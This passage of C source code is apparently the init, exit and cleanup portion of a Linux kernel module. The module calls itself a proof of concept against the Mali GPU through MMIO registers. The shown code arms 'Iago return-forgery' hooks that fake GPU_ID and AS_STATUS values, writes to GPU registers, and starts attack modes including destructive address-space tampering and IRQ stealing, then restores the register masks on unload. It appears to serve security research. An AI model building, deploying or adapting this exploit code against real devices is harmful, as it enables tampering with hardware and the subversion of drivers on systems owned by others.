	}

	p15_replay_started = false;
	p15_irq_mask_restore_pending = false;
}

static void mali_mmio_stop_long_lived_attacks(void)
{
	mali_mmio_cleanup_job_resubmit();

	if (p23_poll_task) {
		unsigned long wait_jiffies;
		unsigned long finished;
		int thread_ret;

		wait_jiffies = msecs_to_jiffies(p23_poll_ms + 1000U);
		finished = wait_for_completion_timeout(&p23_poll_done,
						       wait_jiffies);
		thread_ret = kthread_stop(p23_poll_task);
		p23_poll_task = NULL;
		mmio_check("attack_va_poller_stopped",
			   "finished=%u thread_ret=%d",
			   finished != 0, thread_ret);
	}

	if (l2_restore_pending && mmio.base) {
		u32 observed = 0;
		int ret;

		ret = mali_mmio_write32_checked(&mmio, MALI_REG_L2_MMU_CONFIG,
						l2_restore_value);
		if (!ret)
			ret = mali_mmio_read32_checked(&mmio,
				MALI_REG_L2_MMU_CONFIG, &observed);
		if (ret)
			mmio_check_fail("attack_l2_config_restore", ret, "");
		else
			mmio_check("attack_l2_config_restore",
				   "requested=0x%08x observed=0x%08x matched=%u",
				   l2_restore_value, observed,
				   observed == l2_restore_value);
		l2_restore_pending = false;
	}

	if (irq_mask_restore_pending && mmio.base) {
		u32 observed_gpu = 0;
		u32 observed_job = 0;
		u32 observed_event = 0;
		int ret;

		ret = mali_mmio_write32_checked(&mmio, MALI_REG_GPU_IRQ_MASK,
						irq_mask_restore_gpu);
		if (!ret)
			ret = mali_mmio_write32_checked(&mmio,
				JOB_CONTROL_BASE + JOB_IRQ_MASK, irq_mask_restore_job);
		if (!ret)
			ret = mali_mmio_write32_checked(&mmio,
				JOB_CONTROL_BASE + EVENT_IRQ_MASK, irq_mask_restore_event);
		if (!ret)
			ret = mali_mmio_read32_checked(&mmio, MALI_REG_GPU_IRQ_MASK,
						       &observed_gpu);
		if (!ret)
			ret = mali_mmio_read32_checked(&mmio,
				JOB_CONTROL_BASE + JOB_IRQ_MASK, &observed_job);
		if (!ret)
			ret = mali_mmio_read32_checked(&mmio,
				JOB_CONTROL_BASE + EVENT_IRQ_MASK, &observed_event);
		if (ret) {
			mmio_check_fail("attack_irq_mask_restore", ret, "");
		} else {
			mmio_check("attack_irq_mask_restore",
				   "requested=%08x/%08x/%08x observed=%08x/%08x/%08x matched=%u",
				   irq_mask_restore_gpu, irq_mask_restore_job,
				   irq_mask_restore_event, observed_gpu, observed_job,
				   observed_event,
				   observed_gpu == irq_mask_restore_gpu &&
				   observed_job == irq_mask_restore_job &&
				   observed_event == irq_mask_restore_event);
		}
		irq_mask_restore_pending = false;
	}
}

static int __init mali_mmio_poc_init(void)
{
	int ret;

	mmio_check("init_begin",
		   "phys_base=0x%llx resource_size=0x%x use_device_tree=%d claim_region=%d read_presence_regs=%d run_write_test=%d write_offset=0x%x write_value=0x%08x attack_mode=%u target_as=%u target_js=%u destructive_as_count=%u irq_steal_loops=%u irq_steal_delay_us=%u",
		   phys_base, map_size, use_device_tree, claim_region,
		   read_presence_regs, run_write_test, write_offset, write_value,
		   attack_mode, target_as, target_js, destructive_as_count,
		   irq_steal_loops, irq_steal_delay_us);

	if (attack_mode == ATTACK_GPU_ID_IAGO ||
	    attack_mode == ATTACK_AS_STATUS_IAGO) {
		ret = mali_iago_start(attack_mode);
		if (ret) {
			mmio_check_fail("init", ret,
					"Iago return-forgery setup failed");
			return ret;
		}

		mmio_check("init",
			   "Iago return-forgery hooks armed; raw MMIO mapping skipped");
		return 0;
	}

	ret = mali_mmio_map(&mmio);
	if (ret) {
		mmio_check_fail("map", ret, "init cannot continue");
		return ret;
	}

	ret = mali_mmio_read_selftest(&mmio);
	if (ret)
		goto err_unmap;

	if (run_write_test) {
		ret = mali_mmio_write_selftest(&mmio);
		if (ret)
			goto err_unmap;
	} else {
		mmio_check("write_selftest", "skipped by module parameter");
	}

	ret = mali_mmio_run_attack(&mmio);
	if (ret)
		goto err_unmap;

	mmio_check("init", "MMIO primitive self-test completed");
	return 0;

err_unmap:
	mmio_check_fail("init", ret, "MMIO primitive self-test failed");
	mali_mmio_stop_long_lived_attacks();
	mali_mmio_unmap(&mmio);
	return ret;
}

static void __exit mali_mmio_poc_exit(void)
{
	mmio_check("exit_begin", "unloading module");
	if (active_iago_mode != ATTACK_NONE) {
		mali_iago_stop();
		mmio_check("exit", "Iago hooks removed; module unloaded");
		return;
	}

	mali_mmio_stop_long_lived_attacks();
	mali_mmio_unmap(&mmio);
	mmio_check("exit", "unloaded");
}

module_init(mali_mmio_poc_init);
module_exit(mali_mmio_poc_exit);

MODULE_DESCRIPTION("Mali GPU MMIO primitive PoC");
MODULE_AUTHOR("PaDEx");
MODULE_LICENSE("GPL");
